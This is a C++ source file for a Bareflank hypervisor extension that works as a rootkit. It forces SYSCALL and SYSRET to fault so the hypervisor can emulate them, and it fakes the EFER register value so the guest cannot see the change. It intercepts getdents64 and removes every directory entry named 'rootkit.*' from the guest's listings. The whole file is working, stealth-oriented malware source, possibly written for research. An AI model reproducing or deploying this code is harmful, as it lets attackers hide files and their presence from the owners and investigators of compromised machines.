#include <basic_page_4k_t.hpp>
#include <bf_control_ops.hpp>
#include <bf_debug_ops.hpp>
#include <bf_syscall_t.hpp>
#include <bsl/convert.hpp>
#include <bsl/debug.hpp>
#include <bsl/errc_type.hpp>
#include <bsl/safe_integral.hpp>
#include <cpuid_commands.hpp>

struct msr_entry_t {
    bsl::uint32 msr;
    bsl::uint32 reserved;
    bsl::uint64 val;
};

static syscall::bf_syscall_t g_sys;
static bsl::safe_u16 g_vmid = syscall::BF_ROOT_VMID;
static bsl::safe_u16 g_vpid = syscall::BF_INVALID_ID;
static bsl::safe_u16 g_vsid = syscall::BF_INVALID_ID;

static lib::basic_page_4k_t* g_msr_bitmap{};
static bsl::safe_umx g_msr_bitmap_phys{};
static lib::basic_page_4k_t* g_msr_list_page{};
static bsl::safe_umx g_msr_list_page_phys{};

struct pending_getdents64 {
    bsl::safe_u64 dirents;
    // On iret/syscall, the kernel might have done a context switch, so we need to store cr3
    bsl::safe_u64 cr3;
};

struct pending_syscall {
    bool free = true;
    bsl::safe_u64 rip = 0_u64;

    pending_getdents64 getdents64{};
};
// We are on a single-core system, so we don't need synchronization
// Also bareflank doesn't seem to support dynamic memory allocations, so use a static array here.
static bsl::array<pending_syscall, 1024> g_pending_syscalls{};

using enum syscall::bf_reg_t;

namespace intel
{
    // VM exit reasons (Intel SDM Vol 3, Appendix C)
    static constexpr auto nmi_intercept_exitcode = 0x0_u64;
    static constexpr auto cpuid_intercept_exitcode = 0xA_u64;
    static constexpr auto msr_read_intercept_exitcode = 0x1F_u64;
    static constexpr auto msr_write_intercept_exitcode = 0x20_u64;

    static constexpr auto ud_vector = 0x6_u64;
    static constexpr auto gp_vector = 0xd_u64;

    static constexpr auto efer_sce_bit = 0x1_u64;

    static constexpr auto page_mask = ~0xfff_u64;

    bsl::safe_u16 create_vs(const bsl::safe_u16& vpid, const bsl::safe_u16& ppid)
    {
        auto vsid = g_sys.bf_vs_op_create_vs(vpid, ppid);
        bsl::expects(vsid.is_valid_and_checked());
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_virtual_processor_identifier, 0x1_u64));
        bsl::expects(
            g_sys.bf_vs_op_write(vsid, bf_reg_t_vmcs_link_pointer, 0xFFFFFFFFFFFFFFFF_u64));

        // Allocate 1-page MSR bitmap and set intercept for EFER (Intel SDM Vol 3, §27.6.9):
        //   RDMSR high section: bytes 1024-2047, byte 1040 bit 0
        //   WRMSR high section: bytes 3072-4095, byte 3088 bit 0
        auto msr_bitmap_page = g_sys.bf_mem_op_alloc_page<lib::basic_page_4k_t>(g_msr_bitmap_phys);
        bsl::expects(nullptr != msr_bitmap_page);
        g_msr_bitmap = msr_bitmap_page;

        *g_msr_bitmap->data.at_if(1040_idx) |= 0x01;
        *g_msr_bitmap->data.at_if(3088_idx) |= 0x01;

        // Allocate MSR list page with two entries:
        //   [0]   VM-exit MSR-load: loads host EFER on every VM exit
        //   [16]  VM-entry MSR-load: loads guest EFER (SCE stripped) on every VM entry
        auto msr_list_page = g_sys.bf_mem_op_alloc_page<lib::basic_page_4k_t>(g_msr_list_page_phys);
        bsl::expects(nullptr != msr_list_page);
        g_msr_list_page = msr_list_page;

        auto host_efer = g_sys.bf_intrinsic_op_rdmsr(0xC0000080_u32);
        bsl::expects(host_efer.is_valid_and_checked());

        auto* page = g_msr_list_page->data.m_data;
        reinterpret_cast<msr_entry_t*>(page)->msr = 0xC0000080;
        reinterpret_cast<msr_entry_t*>(page)->reserved = 0;
        reinterpret_cast<msr_entry_t*>(page)->val = host_efer.get();
        reinterpret_cast<msr_entry_t*>(&page[16])->msr = 0xC0000080;
        reinterpret_cast<msr_entry_t*>(&page[16])->reserved = 0;
        reinterpret_cast<msr_entry_t*>(&page[16])->val = 0;

        // Enable MSR bitmaps (bit 28) and secondary controls (bit 31)
        auto proc_ctls_val = 0_u64;
        proc_ctls_val |= 0x10000000_u64;
        proc_ctls_val |= 0x80000000_u64;

        auto exit_ctls_val = 0_u64;
        auto entry_ctls_val = 0_u64;

        entry_ctls_val |= 0x00000200_u64; // IA-32e mode guest (bit 9)

        // Enable VPID (bit 5), RDTSCP (bit 3), INVPCID (bit 12), XSAVES/XRSTORS (bit 20),
        // UWAIT/UMONITOR/TPAUSE (bit 26)
        auto proc2_ctls_val = 0_u64;
        proc2_ctls_val |= 0x00000020_u64;
        proc2_ctls_val |= 0x00000008_u64;
        proc2_ctls_val |= 0x00001000_u64;
        proc2_ctls_val |= 0x00100000_u64;
        proc2_ctls_val |= 0x04000000_u64;

        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_pin_based_vm_execution_ctls, 0_u64));
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_primary_proc_based_vm_execution_ctls,
                                          proc_ctls_val));
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_secondary_proc_based_vm_execution_ctls,
                                          proc2_ctls_val));
        bsl::expects(
            g_sys.bf_vs_op_write(vsid, bf_reg_t_address_of_msr_bitmaps, g_msr_bitmap_phys));

        if (g_sys.is_vs_a_root_vs(vsid)) {
            bsl::expects(g_sys.bf_vs_op_init_as_root(vsid));

            // Strip SCE from guest EFER so the SYSCALL/SYSRET instructions #UD
            auto guest_efer = g_sys.bf_vs_op_read(vsid, bf_reg_t_efer);
            bsl::expects(guest_efer.is_valid_and_checked());
            guest_efer = (guest_efer & ~efer_sce_bit).checked();
            bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_efer, guest_efer));
            reinterpret_cast<msr_entry_t*>(&g_msr_list_page->data.m_data[16])->val =
                guest_efer.get();

            // Enable VM-exit load host EFER (bit 21) and VM-entry load guest EFER (bit 15)
            exit_ctls_val |= 0x200000_u64;
            entry_ctls_val |= 0x8000_u64;
            bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_vmexit_ctls, exit_ctls_val));
            bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_vmentry_ctls, entry_ctls_val));

            bsl::expects(
                g_sys.bf_vs_op_write(vsid, bf_reg_t_vmexit_msr_load_address, g_msr_list_page_phys));
            bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_vmexit_msr_load_count, 1_u64));
            bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_vmentry_msr_load_address,
                                              (g_msr_list_page_phys + 16_u64).checked()));
            bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_vmentry_msr_load_count, 1_u64));

            // Trap #UD and #GP via exception bitmap (bit 6/bit 13)
            auto ud_intercept_bit = (0x1_u64 << ud_vector).checked();
            auto gp_intercept_bit = (0x1_u64 << gp_vector).checked();
            auto except_bits = (ud_intercept_bit | gp_intercept_bit).checked();
            bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_exception_bitmap, except_bits));
        }

        return vsid;
    }

    // See Intel SDM Vol. 2B "SYSRET"
    void emulate_sysret(const bsl::safe_u16& vsid)
    {
        // STAR[63:48] holds the SYSRET base selector
        auto star = g_sys.bf_vs_op_read(vsid, bf_reg_t_star);
        auto sysret_base = ((star >> 48_u64) & 0xFFFF_u64).checked();

        // RIP = RCX
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_rip, g_sys.bf_tls_rcx()));

        // RFLAGS = (R11 & mask) | 2  (SYSRET masks certain flags)
        auto rflags = g_sys.bf_tls_r11();
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_rflags,
                                          ((rflags & 0x3C7FD7_u64) | 0x2_u64).checked()));

        // CS = STAR[63:48]+16, RPL forced to 3 (user mode)
        auto cs_sel = ((sysret_base + 16_u64) | 0x3_u64).checked();
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_cs_selector, cs_sel));
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_cs_attrib, 0xA0FB_u64));
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_cs_limit, 0xFFFFFFFF_u64));
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_cs_base, 0x0_u64));

        // SS = STAR[63:48]+8
        auto ss_sel = (sysret_base + 8_u64).checked();
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_ss_selector, ss_sel));
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_ss_attrib, 0xC0F3_u64));
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_ss_limit, 0xFFFFFFFF_u64));
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_ss_base, 0x0_u64));
    }

    // See Intel SDM Vol. 2B "SYSCALL"
    void emulate_syscall(const bsl::safe_u16& vsid, const bsl::safe_u64& rip)
    {
        // STAR[47:32] holds the SYSCALL CS selector
        auto star = g_sys.bf_vs_op_read(vsid, bf_reg_t_star);
        auto syscall_cs = ((star >> 32_u64) & 0xFFFF_u64).checked();

        // RCX = RIP+2 (return address)
        auto ret_addr = (rip + 2_u64).checked();
        g_sys.bf_tls_set_rcx(ret_addr);

        // R11 = RFLAGS
        auto rflags = g_sys.bf_vs_op_read(vsid, bf_reg_t_rflags);
        bsl::expects(rflags.is_valid_and_checked());
        g_sys.bf_tls_set_r11(rflags);

        // RFLAGS = (old & ~FMASK) & ~RF
        auto fmask = g_sys.bf_vs_op_read(vsid, bf_reg_t_fmask);
        bsl::expects(fmask.is_valid_and_checked());
        auto rf_bit = (0x1_u64 << 16_u64).checked();
        auto new_rflags = ((rflags & ~fmask) & ~rf_bit).checked();
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_rflags, new_rflags));

        // RIP = LSTAR
        auto lstar = g_sys.bf_vs_op_read(vsid, bf_reg_t_lstar);
        bsl::expects(lstar.is_valid_and_checked());
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_rip, lstar));

        // CS = STAR[47:32] & 0xFFFC, RPL forced to 0 (kernel mode)
        auto cs_sel = (syscall_cs & 0xFFFC_u64).checked();
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_cs_selector, cs_sel));
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_cs_attrib, 0xA09B_u64));
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_cs_limit, 0xFFFFFFFF_u64));
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_cs_base, 0x0_u64));

        // SS = STAR[47:32]+8
        auto ss_sel = (syscall_cs + 8_u64).checked();
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_ss_selector, ss_sel));
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_ss_attrib, 0xC093_u64));
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_ss_limit, 0xFFFFFFFF_u64));
        bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_ss_base, 0x0_u64));
    }

    void emulate_efer_msr(const bsl::safe_u16& vsid, const bsl::safe_u64& exit_reason)
    {
        if (exit_reason == msr_read_intercept_exitcode) {
            // Always show SCE bit in EFER, even though it is disabled in hardware
            auto efer = g_sys.bf_vs_op_read(vsid, bf_reg_t_efer);
            bsl::expects(efer.is_valid_and_checked());
            efer |= efer_sce_bit;
            g_sys.bf_tls_set_rax(efer & 0xffffffff_u64);
            g_sys.bf_tls_set_rdx((efer >> 32_u64) & 0xffffffff_u64);
        } else {
            // Strip SCE from guest value and write both VMCS and entry-load list
            auto rax = g_sys.bf_tls_rax();
            auto rdx = g_sys.bf_tls_rdx();
            auto new_efer = (rdx << 32_u64 | rax).checked();
            new_efer = (new_efer & ~efer_sce_bit).checked();
            bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_efer, new_efer));
            reinterpret_cast<msr_entry_t*>(&g_msr_list_page->data.m_data[16])->val = new_efer.get();
        }
    }

    // Translates a guest virtual address to a guest physical address by walking the current pml4
    // page tables.
    bsl::safe_u64 translate_gva_to_gpa_pml4(const bsl::safe_u64& cr3, const bsl::safe_u64& va)
    {
        // https://blog.zolutal.io/understanding-paging/
        // 52-bit PAs
        auto pa_mask = 0xfffffffffffff_u64 & page_mask;
        auto idx_mask = 0x1ff_u64;

        auto pml4_pa = (cr3 & pa_mask).checked();
        auto pml4_idx = ((va >> 39_u64) & idx_mask).checked();
        auto pml4 = g_sys.bf_vm_op_map_direct<uint64_t>(g_vmid, pml4_pa);

        auto pdp_pa = (bsl::to_u64(pml4[pml4_idx.get()]) & pa_mask).checked();
        auto pdp_idx = ((va >> 30_u64) & idx_mask).checked();
        auto pdp = g_sys.bf_vm_op_map_direct<uint64_t>(g_vmid, pdp_pa);

        auto pd_pa = (bsl::to_u64(pdp[pdp_idx.get()]) & pa_mask).checked();
        auto pd_idx = ((va >> 21_u64) & idx_mask).checked();
        auto pd = g_sys.bf_vm_op_map_direct<uint64_t>(g_vmid, pd_pa);

        auto pt_pa = (bsl::to_u64(pd[pd_idx.get()]) & pa_mask).checked();
        auto pt_idx = ((va >> 12_u64) & idx_mask).checked();
        auto pt = g_sys.bf_vm_op_map_direct<uint64_t>(g_vmid, pt_pa);

        auto pa = (bsl::to_u64(pt[pt_idx.get()]) & pa_mask).checked();

        bsl::expects(g_sys.bf_vm_op_unmap_direct(g_vmid, pml4));
        bsl::expects(g_sys.bf_vm_op_unmap_direct(g_vmid, pdp));
        bsl::expects(g_sys.bf_vm_op_unmap_direct(g_vmid, pd));
        bsl::expects(g_sys.bf_vm_op_unmap_direct(g_vmid, pt));

        return (pa + (va & ~page_mask)).checked();
    }

    bsl::safe_u64 corrupt_ret_rip_with_id(const bsl::safe_idx& id)
    {
        return ((bsl::to_u64(0b10) << 62_u64) | bsl::to_u64(id)).checked();
    }

    bool is_corrupted_ret_rip(const bsl::safe_u64& rip)
    {
        return (rip >> 62_u64) == bsl::to_u64(0b10);
    }

    bsl::safe_idx get_corrupted_ret_rip_id(const bsl::safe_u64& rip)
    {
        return bsl::to_idx((rip & bsl::to_u64(UINT32_MAX)).checked());
    }
}

extern "C" void bootstrap_entry(bsl::safe_u16::value_type ppid) noexcept
{
    bsl::expects(g_vpid == syscall::BF_INVALID_ID);
    bsl::expects(g_vsid == syscall::BF_INVALID_ID);

    g_vpid = g_sys.bf_vp_op_create_vp(g_vmid);
    bsl::expects(!g_vpid.is_invalid());

    g_vsid = intel::create_vs(g_vpid, bsl::to_u16(ppid));
    bsl::expects(!g_vsid.is_invalid());

    auto ret = g_sys.bf_vs_op_run(g_vmid, g_vpid, g_vsid);
    if (!ret) {
        bsl::print<bsl::V>() << "vs_op_run failed: " << bsl::here();
        return syscall::bf_control_op_exit();
    }
}

extern "C" void fail_entry(bsl::safe_u64::value_type, bsl::safe_u64::value_type) noexcept
{
    bsl::alert() << "Fast fail not supported\n" << bsl::here();
    return syscall::bf_control_op_exit();
}

static void intercept_getdents64(const pending_getdents64& getdents64)
{
    struct linux_dirent64_hdr {
        uint64_t d_ino;
        int64_t d_off;
        unsigned short d_reclen;
        unsigned char d_type;
    };
    // Cannot use sizeof because of struct padding
    constexpr bsl::uintmx dirent64_hdr_size = 19;

    struct dirent_ptr {
        bsl::safe_u64 va;
        bsl::uint8* page;
    };
    dirent_ptr read;
    read.va = getdents64.dirents;
    auto pa = intel::translate_gva_to_gpa_pml4(getdents64.cr3, read.va);
    read.page = g_sys.bf_vm_op_map_direct<bsl::uint8>(g_vmid, pa & intel::page_mask);
    dirent_ptr write = read;

    auto count = g_sys.bf_tls_rax().checked();
    auto end_va = (read.va + count).checked();

    auto read_buf = [&](bsl::uint8* buf, const bsl::safe_umx& len)
    {
        bsl::expects(len < 0x1000_umx);
        auto next_va = (read.va + bsl::to_u64(len)).checked();
        auto cur_page = (read.va & intel::page_mask).checked();
        auto next_page = (next_va & intel::page_mask).checked();
        bsl::expects(next_va <= end_va);
        if (cur_page == next_page) {
            // Same page, can just copy
            bsl::builtin_memcpy(buf, read.page + (read.va & ~intel::page_mask).get(), len);
        } else {
            // Page break: Copy remaining and switch to new page (if not at end_va).
            auto remaining = (next_page - read.va).checked();
            bsl::builtin_memcpy(buf, read.page + (read.va & ~intel::page_mask).get(), remaining);

            if (next_va < end_va) {
                if (read.page != write.page)
                    bsl::expects(g_sys.bf_vm_op_unmap_direct(g_vmid, read.page));

                if ((write.va & intel::page_mask) != next_page) {
                    auto pa = intel::translate_gva_to_gpa_pml4(getdents64.cr3, read.va + remaining);
                    read.page = g_sys.bf_vm_op_map_direct<bsl::uint8>(g_vmid,
                                                                      pa & intel::page_mask);
                } else {
                    read.page = write.page;
                }

                if (remaining != len)
                    bsl::builtin_memcpy(buf + remaining.get(), read.page,
                                        (len - remaining).checked());
            }
        }
        read.va = next_va;
    };
    auto write_buf = [&](const bsl::uint8* buf, const bsl::safe_umx& len)
    {
        bsl::expects(len < 0x1000_umx);
        auto next_va = (write.va + bsl::to_u64(len)).checked();
        auto cur_page = (write.va & intel::page_mask).checked();
        auto next_page = (next_va & intel::page_mask).checked();
        bsl::expects(next_va <= end_va);
        if (cur_page == next_page) {
            // Same page, can just copy
            bsl::builtin_memcpy(write.page + (write.va & ~intel::page_mask).get(), buf, len);
        } else {
            // Page break: Copy remaining and switch to new page (if not at end_va).
            auto remaining = (next_page - write.va).checked();
            bsl::builtin_memcpy(write.page + (write.va & ~intel::page_mask).get(), buf, remaining);

            if (next_va < end_va) {
                if (write.page != read.page)
                    bsl::expects(g_sys.bf_vm_op_unmap_direct(g_vmid, write.page));

                if ((read.va & intel::page_mask) != next_page) {
                    auto pa = intel::translate_gva_to_gpa_pml4(getdents64.cr3,
                                                               write.va + remaining);
                    write.page = g_sys.bf_vm_op_map_direct<bsl::uint8>(g_vmid,
                                                                       pa & intel::page_mask);
                } else {
                    write.page = read.page;
                }

                if (remaining != len)
                    bsl::builtin_memcpy(write.page, buf + remaining.get(),
                                        (len - remaining).checked());
            }
        }
        write.va = next_va;
    };

    linux_dirent64_hdr hdr;
    while (read.va < end_va) {
        bsl::uint8 name[256]{};
        read_buf(reinterpret_cast<bsl::uint8*>(&hdr), bsl::to_umx(dirent64_hdr_size));
        read_buf(name, bsl::to_umx(hdr.d_reclen - dirent64_hdr_size));
        if (name[0] == 'r' && name[1] == 'o' && name[2] == 'o' && name[3] == 't' &&
            name[4] == 'k' && name[5] == 'i' && name[6] == 't' && name[7] == '.') {
            bsl::print<bsl::V>() << "Hide: " << reinterpret_cast<char*>(name) << bsl::endl;
        } else {
            write_buf(reinterpret_cast<const bsl::uint8*>(&hdr), bsl::to_umx(dirent64_hdr_size));
            write_buf(name, bsl::to_umx(hdr.d_reclen - dirent64_hdr_size));
        }
    }

    bsl::expects(g_sys.bf_vm_op_unmap_direct(g_vmid, read.page));
    if (read.page != write.page)
        bsl::expects(g_sys.bf_vm_op_unmap_direct(g_vmid, write.page));

    g_sys.bf_tls_set_rax((write.va - getdents64.dirents).checked());
}

static bsl::errc_type vmexit_gp(const bsl::safe_u16& vsid)
{
    auto ret_rip = g_sys.bf_tls_rcx();
    if (intel::is_corrupted_ret_rip(ret_rip)) {
        // iret with corrupted ret rip, which means this is a hooked syscall exit.
        auto id = intel::get_corrupted_ret_rip_id(ret_rip);
        pending_syscall* syscall = g_pending_syscalls.at_if(id);
        bsl::expects(syscall);
        syscall->free = true;
        intercept_getdents64(syscall->getdents64);

        // Since we don't want to crash, we need to restore the rip on the stack back to its
        // intended value.
        auto rsp_pa = intel::translate_gva_to_gpa_pml4(g_sys.bf_vs_op_read(vsid, bf_reg_t_cr3),
                                                       g_sys.bf_vs_op_read(vsid, bf_reg_t_rsp));
        auto rsp_page = g_sys.bf_vm_op_map_direct<bsl::uint64>(g_vmid, rsp_pa & intel::page_mask);
        auto page_off = ((rsp_pa & ~intel::page_mask) / 8_u64).checked();

        // Restore rip on the stack and restart
        bsl::uint64* rip_ptr = &rsp_page[page_off.get()];
        bsl::expects(*rip_ptr == ret_rip.get());
        *rip_ptr = syscall->rip.get();

        // We're on a single-core system, not flushing is fine.
        bsl::expects(g_sys.bf_vm_op_unmap_direct(g_vmid, rsp_page));

        return g_sys.bf_vs_op_run_current();
    }
    return bsl::errc_failure;
}

static bsl::errc_type vmexit_ud(const bsl::safe_u16& vsid)
{
    // Canonical address test: kernel RIP has bit 63 set, user RIP has bit 63 clear
    auto kernel_rip_mask = 0xFF00000000000000_u64;

    auto rip = g_sys.bf_vs_op_read(vsid, bf_reg_t_rip);
    bsl::expects(rip.is_valid_and_checked());

    if ((rip & kernel_rip_mask) == kernel_rip_mask) {
        // RIP in kernel space, guest executed SYSRET in CPL0
        auto ret_rip = g_sys.bf_tls_rcx();
        if (intel::is_corrupted_ret_rip(ret_rip)) {
            // Corrupted ret rip, so this is a getdents return, intercept and uncorrupt rcx
            auto id = intel::get_corrupted_ret_rip_id(ret_rip);
            pending_syscall* syscall = g_pending_syscalls.at_if(id);
            bsl::expects(syscall);
            syscall->free = true;
            intercept_getdents64(syscall->getdents64);

            g_sys.bf_tls_set_rcx(syscall->rip);
        }

        intel::emulate_sysret(vsid);
        return g_sys.bf_vs_op_run_current();
    }

    if ((rip & kernel_rip_mask) == 0_u64) {
        // RIP in user space, guest executed SYSCALL in CPL3
        intel::emulate_syscall(vsid, rip);

        if (g_sys.bf_tls_rax() == 217_u64) {
            // Getdents, find valid id and corrupt rcx(=rip) to that.
            bsl::safe_idx id = bsl::to_idx(g_pending_syscalls.size());
            for (bsl::safe_idx i = 0_idx; i < g_pending_syscalls.size(); i += 1_idx) {
                if (!g_pending_syscalls.at_if(i)->free)
                    continue;
                id = i;
                break;
            }
            if (id != bsl::to_idx(g_pending_syscalls.size())) {
                pending_syscall* syscall = g_pending_syscalls.at_if(id);
                syscall->free = false;
                syscall->rip = g_sys.bf_tls_rcx();
                syscall->getdents64.dirents = g_sys.bf_tls_rsi();
                syscall->getdents64.cr3 = g_sys.bf_vs_op_read(vsid, bf_reg_t_cr3);

                auto ret_rip = intel::corrupt_ret_rip_with_id(id);
                g_sys.bf_tls_set_rcx(ret_rip);
            } else {
                bsl::print<bsl::V>() << "Too many pending syscalls, skipping hook" << bsl::endl;
            }
        }

        return g_sys.bf_vs_op_run_current();
    }

    bsl::error() << "unexpected #UD at non-canonical rip: " << bsl::hex(rip) << bsl::endl;
    return bsl::errc_failure;
}

static bsl::errc_type vmexit_msr(const bsl::safe_u16& vsid, bsl::safe_u64 exit_reason)
{
    auto msr = g_sys.bf_tls_rcx();
    if (msr == 0xC0000080_u64) {
        intel::emulate_efer_msr(vsid, exit_reason);
    } else {
        bsl::error() << "Invalid msr intercepted: " << bsl::hex(msr) << bsl::endl;
        g_sys.bf_tls_set_rdx(0_u64);
        g_sys.bf_tls_set_rax(0_u64);
    }

    return g_sys.bf_vs_op_advance_ip_and_run_current();
}

static bsl::errc_type vmexit_cpuid(const bsl::safe_u16& vsid)
{
    auto rax = g_sys.bf_tls_rax();
    auto rcx = g_sys.bf_tls_rcx();

    if (bsl::to_u32_unsafe(rax) == loader::CPUID_COMMAND_EAX) {
        switch (bsl::to_u32_unsafe(rcx).get()) {
        case loader::CPUID_COMMAND_ECX_STOP.get():
        {
            // Restore SCE before promoting so the guest sees the real EFER
            auto efer = g_sys.bf_vs_op_read(vsid, bf_reg_t_efer);
            bsl::expects(efer.is_valid_and_checked());
            efer |= intel::efer_sce_bit;
            bsl::expects(g_sys.bf_vs_op_write(vsid, bf_reg_t_efer, efer));
            g_sys.bf_tls_set_rax(loader::CPUID_COMMAND_RAX_SUCCESS);
            return g_sys.bf_vs_op_promote(vsid);
        }
        case loader::CPUID_COMMAND_ECX_REPORT_ON.get():
        case loader::CPUID_COMMAND_ECX_REPORT_OFF.get():
        {
            g_sys.bf_tls_set_rax(loader::CPUID_COMMAND_RAX_SUCCESS);
            return g_sys.bf_vs_op_advance_ip_and_run_current();
        }
        default:
        {
            bsl::error() << "unsupported cpuid command " << bsl::hex(rcx) << bsl::endl;
            g_sys.bf_tls_set_rax(loader::CPUID_COMMAND_RAX_FAILURE);
            return g_sys.bf_vs_op_advance_ip_and_run_current();
        }
        }
    }

    auto rbx = g_sys.bf_tls_rbx();
    auto rdx = g_sys.bf_tls_rdx();
    asm volatile("cpuid"
                 : "+a"(rax.data_as_ref()), "+b"(rbx.data_as_ref()), "+c"(rcx.data_as_ref()),
                   "+d"(rdx.data_as_ref()));
    g_sys.bf_tls_set_rax(rax);
    g_sys.bf_tls_set_rbx(rbx);
    g_sys.bf_tls_set_rcx(rcx);
    g_sys.bf_tls_set_rdx(rdx);

    return g_sys.bf_vs_op_advance_ip_and_run_current();
}

extern "C" void vmexit_entry(bsl::safe_u16::value_type vsid,
                             bsl::safe_u64::value_type exit_reason) noexcept
{
    auto errc = bsl::errc_failure;

    switch (exit_reason) {
    case intel::nmi_intercept_exitcode.get():
    {
        // #UD is delivered as exception/NMI exit (reason 0) with vector 6 in interruption info
        auto intr_info = g_sys.bf_vs_op_read(bsl::to_u16(vsid),
                                             bf_reg_t_vmexit_interruption_information);
        bsl::expects(intr_info.is_valid_and_checked());
        if ((intr_info & 0xFF_u64) == intel::ud_vector)
            errc = vmexit_ud(bsl::to_u16(vsid));
        else if ((intr_info & 0xFF_u64) == intel::gp_vector)
            errc = vmexit_gp(bsl::to_u16(vsid));
        break;
    }
    case intel::cpuid_intercept_exitcode.get():
    {
        errc = vmexit_cpuid(bsl::to_u16(vsid));
        break;
    }
    case intel::msr_read_intercept_exitcode.get():
    case intel::msr_write_intercept_exitcode.get():
    {
        errc = vmexit_msr(bsl::to_u16(vsid), bsl::to_u64(exit_reason));
        break;
    }
    default:
    {
        bsl::error() << "unsupported vmexit: " << bsl::hex(bsl::to_u64(exit_reason)) << bsl::endl;
        syscall::bf_debug_op_dump_vs(bsl::to_u16(vsid));
        break;
    }
    }

    if (!errc) {
        bsl::print<bsl::V>() << bsl::here();
        return syscall::bf_control_op_exit();
    }
}

extern "C" void ext_main_entry(bsl::uint32 version) noexcept
{
    auto errc = g_sys.initialize(bsl::to_u32(version), &bootstrap_entry, &vmexit_entry,
                                 &fail_entry);
    if (!errc) {
        bsl::print<bsl::V>() << bsl::here();
        return syscall::bf_control_op_exit();
    }

    return syscall::bf_control_op_wait();
}
